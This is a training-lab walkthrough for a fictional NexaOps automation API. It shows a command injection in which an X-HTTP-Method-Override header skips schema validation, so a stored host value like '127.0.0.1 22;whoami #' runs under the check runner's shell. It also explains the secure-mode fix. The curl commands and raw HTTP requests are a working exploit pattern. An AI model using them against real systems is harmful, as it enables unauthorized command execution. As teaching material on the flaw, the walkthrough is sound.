# Walkthrough — Automation API: a synthetic check saved through a method override

**Account:** `marcus.chen` (Operator) · **API:** REST, `http://127.0.0.1:8480/api/v2` · **Worker:**
`synthetic-check-01` (Debian, `/bin/sh` = dash)

## 1. Get a key and read the API reference

1. Sign in to NexaOps as `marcus.chen` and open **Developers** (or **My account → API access**). Copy your key:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...        # your key
   export NX=http://127.0.0.1:8480
   ```

2. Read the synthetic check operations:

   ```bash
   curl -s $NX/api/openapi.json | python3 -c '
   import json, sys
   paths = json.load(sys.stdin)["paths"]
   for p in ("/v2/checks", "/v2/checks/{id}", "/v2/checks/{id}/run"):
       print(p, json.dumps(paths[p], indent=1))'
   ```

   Three things matter:
   - `PATCH /v2/checks/{id}` takes `host` with the pattern `^[A-Za-z0-9.-]{1,253}$`, `port` as an integer and
     no other fields (`additionalProperties: false`);
   - its description says clients that cannot send PATCH may send `POST` with `X-HTTP-Method-Override: PATCH`;
   - `POST /v2/checks/{id}/run` runs a stored check and returns the runner's output.

## 2. Use the endpoints normally

3. List the checks and run one:

   ```bash
   curl -s -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/checks
   curl -s -X POST -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/checks/102/run
   ```

   The run answers `"status": "up"` and an `output` array (empty when the port answers; `nc`'s error when it does
   not — a hint that a program runs on the runner).

4. Change a check the documented way:

   ```bash
   curl -s -X PATCH -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"host": "db-02.nexaops.internal", "port": 5432}' $NX/api/v2/checks/102
   ```

## 3. Find the path around the schema

5. The documented PATCH refuses a separator in the host:

   ```bash
   curl -s -X PATCH -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -d '{"host": "127.0.0.1 22;whoami #"}' $NX/api/v2/checks/102
   ```

   `422 validation_failed`: `body.host does not match ^[A-Za-z0-9.-]{1,253}$`.

6. Send the same update the way the description allows for proxies — as POST with an override header:

   ```bash
   curl -s -X POST -H "Authorization: Bearer $NEXAOPS_API_KEY" -H 'Content-Type: application/json' \
     -H 'X-HTTP-Method-Override: PATCH' \
     -d '{"host": "127.0.0.1 22;whoami #"}' $NX/api/v2/checks/102
   ```

   `200`, and the stored check now has `"host": "127.0.0.1 22;whoami #"`. The request was routed as PATCH, but
   the schema check only runs when the method *on the wire* is PATCH, so it was skipped. Nothing ran yet: the
   host is only stored.

## 4. Execute the objective

7. Run the stored check:

   ```bash
   curl -s -X POST -H "Authorization: Bearer $NEXAOPS_API_KEY" $NX/api/v2/checks/102/run
   ```

   The runner builds `nc -z -w 2 127.0.0.1 22;whoami # 5432` for `/bin/sh`: `nc` checks port 22, `whoami` runs,
   and `#` comments out the stored port. `output` ends with `svc-agent`. `$(whoami).nexaops.internal` as the
   host works too (the output then shows the name `nc` could not resolve).

The two requests as raw HTTP:

```http
POST /api/v2/checks/102 HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
X-HTTP-Method-Override: PATCH
Content-Type: application/json

{"host": "127.0.0.1 22;whoami #"}
```

```http
POST /api/v2/checks/102/run HTTP/1.1
Host: 127.0.0.1:8480
Authorization: Bearer nxo_live_...
Content-Length: 0
```

## How completion is detected

`whoami` on the worker is an audit wrapper: it records the call and the request it belongs to. The Academy marks
the lab solved when `synthetic-check-01` reports a `whoami` execution inside a `checks.run` operation in
vulnerable mode — the later run of the stored check, not the update that stored it. Resetting the lab restores
the four original checks.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure** (the reset restores the original checks).
2. The documented PATCH with `db-02.nexaops.internal` and **Run** still work.
3. The POST with `X-HTTP-Method-Override: PATCH` and `"host": "127.0.0.1 22;whoami #"` now answers `400` with
   `"host must be a host name or IP address."`, and a host stored earlier in vulnerable mode is refused again
   when the check runs.

## Why the fix works

```python
host = require_host(changes["host"])                               # when the check is stored ...
host = require_host(str(check["host"]))                            # ... and again when it runs
ctx.run(["nc", "-z", "-w", "2", "--", host, str(port)])            # execve(): no shell
```

The worker no longer depends on which method or route delivered the update, and the stored value is checked
where it is used. Fixing the API alone (validating overridden requests too) would close this path, but not the
next one that stores a check — an import, a v1 client, a database restore.
